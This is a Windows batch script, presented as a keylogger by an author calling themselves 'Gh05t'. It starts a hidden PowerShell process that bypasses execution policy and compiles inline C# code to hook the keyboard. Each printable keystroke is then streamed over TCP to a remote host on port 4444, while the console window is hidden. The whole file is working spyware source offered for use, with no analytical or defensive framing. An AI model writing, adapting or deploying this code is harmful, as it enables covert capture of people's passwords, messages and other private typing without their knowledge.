    @echo off
    title KEYLOGGER - HIDDEN - Gh05t MODE
    color 0a
    cls
    echo.
    echo  
    echo.
    color 0c
    cls

echo ##################################################
echo #                                                #
echo #            >>> Created by Gh05t <<<            #
echo #                                                #
echo ##################################################
echo.
    echo  [1] Connecting...
    timeout /t 1 >nul
    start /b powershell -WindowStyle Hidden -ep bypass -c "$c=New-Object Net.Sockets.TCPClient('VICTIM_IP',4444);$s=$c.GetStream();$src='using System;using System.Runtime.InteropServices;using System.Windows.Forms;public class KLog{private const int WH_KEYBOARD_LL=13,WM_KEYDOWN=0x100;private delegate IntPtr LowLevelKeyboardProc(int nCode,IntPtr wParam,IntPtr lParam);private static LowLevelKeyboardProc _proc=HookCallback;private static IntPtr _hookID=IntPtr.Zero;[DllImport(\"user32.dll\")]static extern IntPtr SetWindowsHookEx(int id,LowLevelKeyboardProc lpfn,IntPtr hMod,uint threadId);[DllImport(\"user32.dll\")]static extern bool UnhookWindowsHookEx(IntPtr hhk);[DllImport(\"user32.dll\")]static extern IntPtr CallNextHookEx(IntPtr hhk,int nCode,IntPtr wParam,IntPtr lParam);[DllImport(\"kernel32.dll\")]static extern IntPtr GetModuleHandle(string n);private static IntPtr HookCallback(int nCode,IntPtr wParam,IntPtr lParam){if(nCode>=0&&wParam==(IntPtr)WM_KEYDOWN){int vk=Marshal.ReadInt32(lParam);char ch=(char)vk;if(ch>=32&&ch<=126){byte[] b=System.Text.Encoding.ASCII.GetBytes(ch.ToString());Program.s.Write(b,0,b.Length);Program.s.Flush();}}return CallNextHookEx(_hookID,nCode,wParam,lParam);}public static void Start(){_hookID=SetWindowsHookEx(WH_KEYBOARD_LL,_proc,GetModuleHandle(null),0);Application.Run();UnhookWindowsHookEx(_hookID);}}public class Program{public static System.Net.Sockets.NetworkStream s;public static void Main(){KLog.Start();}}';Add-Type -TypeDefinition $src -ReferencedAssemblies System.Windows.Forms;[Program]::s=$s;[Program]::Main()"

    echo  [OK] CONNECTED! Hiding CMD in 2 sec...
    timeout /t 2 >nul
    cls
    echo.
    echo  KEYLOGGER ACTIVE (CMD HIDDEN)
    echo  Type anywhere - Victus is receiving!
    echo.
    echo  [X] To STOP: Task Manager → End "powershell.exe"
    echo.
    pause >nul
